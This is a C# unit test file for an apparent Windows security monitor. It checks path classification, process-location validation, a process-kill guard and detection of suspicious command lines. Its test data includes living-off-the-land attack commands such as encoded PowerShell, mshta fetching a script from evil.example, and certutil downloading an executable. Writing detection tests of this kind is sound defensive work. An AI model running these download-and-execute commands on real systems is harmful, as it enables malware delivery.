using SentinelLite.Core.Actions;
using SentinelLite.Infrastructure.Windows.Platform;

namespace SentinelLite.Tests.Windows;

public sealed class WindowsSecurityProfileTests
{
    private static readonly WindowsSecurityProfile P = new(new WindowsPathEnvironment(
        @"C:\Windows", @"C:\Program Files", @"C:\Program Files (x86)", @"C:\Users", @"C:\Users\Public",
        [@"C:\Users\u\AppData\Local\Temp\"]));

    [Theory]
    [InlineData(@"C:\Users\u\AppData\Local\Temp\x.exe", true)]
    [InlineData(@"C:\Windows\Temp\x.exe", true)]
    [InlineData(@"C:\Users\Public\x.exe", true)]
    [InlineData(@"C:\Users\u\AppData\Roaming\x\x.exe", true)]
    [InlineData(@"C:\Users\u\Downloads\setup.exe", true)]
    [InlineData(@"c:\users\U\downloads\setup.exe", true)]
    [InlineData(@"C:\Users\u\AppData\Local\Programs\x.exe", false)]
    [InlineData(@"C:\Users\u\Documents\x.exe", false)]
    [InlineData(@"C:\Program Files\x.exe", false)]
    [InlineData(@"C:\Windows\System32\x.exe", false)]
    [InlineData(@"\\?\C:\Users\Public\x.exe", true)]
    public void User_writable(string path, bool expected) => Assert.Equal(expected, P.IsUserWritableLocation(path));

    [Theory]
    [InlineData(@"C:\Users\u\Documents\x.exe", true)]
    [InlineData(@"C:\Windows\Temp\x.exe", true)]
    [InlineData(@"C:\Program Files\x.exe", false)]
    public void User_controlled(string path, bool expected) => Assert.Equal(expected, P.IsUserControlledLocation(path));

    [Theory]
    [InlineData(@"C:\Windows\System32\x.exe", true)]
    [InlineData(@"C:\Program Files (x86)\x.exe", true)]
    [InlineData(@"C:\Windows\Temp\x.exe", false)]
    [InlineData(@"C:\Users\u\x.exe", false)]
    [InlineData(@"C:\Windows2\x.exe", false)]
    public void Standard_system(string path, bool expected) => Assert.Equal(expected, P.IsStandardSystemLocation(path));

    [Theory]
    [InlineData("svchost", @"C:\Windows\System32\svchost.exe", true)]
    [InlineData("svchost", @"C:\Windows\SysWOW64\svchost.exe", true)]
    [InlineData("svchost", @"C:\Windows\svchost.exe", false)]
    [InlineData("svchost", @"C:\Users\u\AppData\Roaming\svchost.exe", false)]
    [InlineData("explorer", @"C:\Windows\explorer.exe", true)]
    [InlineData("svchost", @"C:\Windows\System32\sub\svchost.exe", false)]
    public void Legitimate_system_location(string name, string path, bool expected) =>
        Assert.Equal(expected, P.IsLegitimateSystemProcessLocation(name, path));

    [Theory]
    [InlineData("powershell.exe -NoP -enc SQBFAFgA", true)]
    [InlineData("powershell -EncodedCommand SQBFAFgA", true)]
    [InlineData("pwsh -e SQBFAFgA", true)]
    [InlineData("powershell -File script.ps1 -Environment prod", false)]
    [InlineData("pwsh -e abc", false)]
    [InlineData("powershell -ExecutionPolicy Bypass -File a.ps1", false)]
    [InlineData("mshta http://evil.example/a.hta", true)]
    [InlineData("mshta vbscript:Execute(\"x\")", true)]
    [InlineData("certutil -urlcache -split -f http://x/a.exe", true)]
    [InlineData("certutil -hashfile a.exe SHA256", false)]
    [InlineData(@"rundll32.exe C:\Users\u\AppData\Roaming\evil.dll,Start", true)]
    [InlineData(@"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL", false)]
    public void Suspicious_command_lines(string cmd, bool expected) => Assert.Equal(expected, P.MatchSuspiciousCommandLine(cmd).Count > 0);

    [Theory]
    [InlineData("LocalSystem", true)]
    [InlineData(@"NT AUTHORITY\SYSTEM", true)]
    [InlineData("S-1-5-18", true)]
    [InlineData(@"NT AUTHORITY\LocalService", false)]
    [InlineData(null, false)]
    public void Privileged_accounts(string? account, bool expected) => Assert.Equal(expected, P.IsPrivilegedAccount(account));

    [Theory]
    [InlineData("lsass.exe", @"C:\Windows\System32\lsass.exe", 700, KillPolicy.Blocked)]
    [InlineData("csrss", @"C:\Windows\System32\csrss.exe", 600, KillPolicy.Blocked)]
    [InlineData("System", null, 4, KillPolicy.Blocked)]
    [InlineData("Idle", null, 0, KillPolicy.Blocked)]
    [InlineData("lsass.exe", @"C:\Users\u\AppData\Roaming\lsass.exe", 9000, KillPolicy.Allowed)]
    [InlineData("spoolsv.exe", @"C:\Windows\System32\spoolsv.exe", 2000, KillPolicy.StrongWarning)]
    [InlineData("notepad.exe", @"C:\Program Files\Notepad\notepad.exe", 3000, KillPolicy.Allowed)]
    public void Kill_guard(string name, string? path, int pid, KillPolicy expected) =>
        Assert.Equal(expected, ActionGuard.EvaluateKill(P, name, path, pid));

    [Theory]
    [InlineData("RpcSs", true)]
    [InlineData("rpcss", true)]
    [InlineData("WinDefend", true)]
    [InlineData("Spooler", false)]
    public void Critical_services(string name, bool expected) => Assert.Equal(expected, P.IsCriticalService(name));
}
